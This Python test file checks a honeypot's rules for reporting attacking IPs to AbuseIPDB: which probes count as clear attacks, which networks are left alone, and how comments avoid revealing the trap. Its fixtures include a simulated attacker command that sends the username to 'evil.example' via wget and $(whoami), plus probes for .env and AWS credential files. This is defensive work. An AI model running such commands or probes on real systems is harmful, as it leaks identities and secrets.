"""Reports are public and name real IPs, so the rules for who gets one are tested hard."""
import json
import re
import urllib.error

from stats import report_abuse as ra
from stats.reputation import open_db, report_totals
from tests.test_honeytrail import env  # noqa: F401

NOW = 1_800_000_000
OK = {"totalReports": 0, "usageType": "Data Center/Web Hosting/Transit", "isp": "Some Host", "domain": "host.example"}


def attacker(**kw):
    s = ra.Seen()
    for k, v in {"used": NOW - 60, **kw}.items():
        setattr(s, k, v)
    return s


def api_with(check, log, fail=None):
    def api(method, endpoint, key, **p):
        log.append((endpoint, p))
        if endpoint == "report" and fail:
            raise urllib.error.HTTPError("u", fail, "no", {}, None)
        return check(p["ipAddress"]) if endpoint == "check" else {}
    return api


def test_only_clear_attacks_count(env):  # noqa: F811
    client, _, cfg, events = env
    cfg.canary_webhook_token = "hook"

    def get(ip, *paths):
        for p in paths:
            client.get(p, environ_base={"REMOTE_ADDR": ip})
    get("8.8.1.1", "/", "/shop/", "/.env", "/wp-config.php.bak")                                   # a curious reader
    get("8.8.1.2", "/.env", "/.env.bak", "/.git/config", "/.aws/credentials", "/wp-config.php.bak", "/config.json")
    get("8.8.1.3", "/a/.env", "/b/.env", "/c/.env", "/d/.env", "/e/.env", "/f/.env")               # hunted, got nothing
    for ip in ("8.8.1.4", "8.8.1.9"):
        client.post("/wp-json/cw-hooks/v1/hook", json={"memo": "x", "src_ip": ip}, environ_base={"REMOTE_ADDR": "192.0.2.1"})
    path = events.__self__.path if hasattr(events, "__self__") else None
    import glob
    files = [path] if path else glob.glob(cfg.event_log + "*")
    seen = ra.collect(files, None, cfg, None, ra.ignored_networks("8.8.1.9"))
    clear = {ip for ip, s in seen.items() if ra.judge(s)}
    assert clear == {"8.8.1.2", "8.8.1.4"}, clear


def test_ssh_needs_a_login_and_a_clear_goal(tmp_path, env):  # noqa: F811
    cfg = env[2]
    log = tmp_path / "ssh.jsonl"
    rows = [("1.1.1.1", "ssh_login", {"success": False}), ("1.1.1.1", "ssh_login", {"success": True}),
            ("1.1.1.1", "ssh_command", {"cmd": "wget http://evil.example/$(whoami)"}),
            ("1.1.1.2", "ssh_login", {"success": True}), ("1.1.1.2", "ssh_command", {"cmd": "hello"}),
            ("1.1.1.3", "ssh_login", {"success": False})]
    log.write_text("".join(json.dumps({"ts": "2026-12-30T10:00:00Z", "event": e, "ip": ip, **f}) + "\n" for ip, e, f in rows))
    seen = ra.collect([str(log)], None, cfg, None, [])
    clear = {ip: ra.judge(s) for ip, s in seen.items() if ra.judge(s)}
    assert set(clear) == {"1.1.1.1"}
    ts, cats, comment = clear["1.1.1.1"]
    assert cats == [15, 18, 22] and "1 failed" in comment and "2026-12-30 10:00" in comment
    assert "evil" not in comment and "whoami" not in comment, "attacker text is never copied out"


def test_comments_never_give_the_trap_away():
    s = attacker(stole=NOW - 50, probes={f"/{i}/.env" for i in range(9)}, got_in=True, goals={"Install a program"}, ssh_at=NOW, ran=2)
    text = ra.judge(s)[2].lower()
    assert not re.search(r"copperwick|candle|canary|planted|amazon|aws|\.env|decoy|\d+\.\d+\.\d+\.\d+", text) and len(text) < 1024


def test_who_is_left_alone():
    assert ra.leave_alone(OK) is None
    for extra in ({"isWhitelisted": True}, {"isTor": True}, {"usageType": "Mobile ISP"}, {"isp": "Cloudflare, Inc."}, {"isp": "STARLINK"}, {"domain": "censys.io"},
                  {"hostnames": ["scan-01.shodan.io"]}, {"domain": "google.com", "isp": "Google LLC"}):
        assert ra.leave_alone({**OK, **extra}), extra
    assert ra.leave_alone({**OK, "isp": "Google LLC", "domain": "google.com",
                           "hostnames": ["1.2.3.4.bc.googleusercontent.com"]}) is None, "anyone can rent these"
    home = {**OK, "usageType": "Fixed Line ISP"}
    assert ra.leave_alone(home, only_used=True) and ra.leave_alone(home) is None and ra.leave_alone(OK, only_used=True) is None


def test_practice_sends_no_reports_and_send_files_one_a_day(tmp_path):
    db, log = open_db(str(tmp_path / "a.sqlite3")), []
    seen = {"1.1.1.1": attacker(), "1.0.0.1": attacker(used=NOW - 99), "10.0.0.1": attacker(), "9.9.9.9": attacker(used=NOW - 60 * ra.DAY)}
    api = api_with(lambda ip: {**OK, "totalReports": 0 if ip == "1.1.1.1" else 7}, log)
    rows, _, _ = ra.run(db, seen, "k", False, api, NOW)
    assert [r["ip"] for r in rows] == ["1.1.1.1", "1.0.0.1"], "private and too-old ones are out"
    assert {c for c, _ in log} == {"check"} and report_totals(db) is None
    ra.run(db, seen, "k", True, api, NOW)
    assert [p["ip"] for c, p in log if c == "report"] == ["1.1.1.1", "1.0.0.1"]
    t = report_totals(db)
    assert (t["ips"], t["new_ips"]) == (2, 1) and "1.1.1.1" not in json.dumps(t)
    assert ra.run(db, seen, "k", True, api, NOW + 3 * ra.DAY)[0] == [], "the same attack is never reported twice"


def test_an_ip_that_cannot_be_checked_is_not_reported(tmp_path):
    def broken(*a, **k):
        raise OSError
    db = open_db(str(tmp_path / "a.sqlite3"))
    assert ra.run(db, {"1.1.1.1": attacker()}, "k", True, broken, NOW) == ([], [], 1)
    log = []
    ra.run(db, {"1.1.1.1": attacker(), "1.0.0.1": attacker()}, "k", True, api_with(lambda ip: OK, log, 429), NOW)
    assert [c for c, _ in log].count("report") == 1 and report_totals(db) is None, "stops when AbuseIPDB says stop"
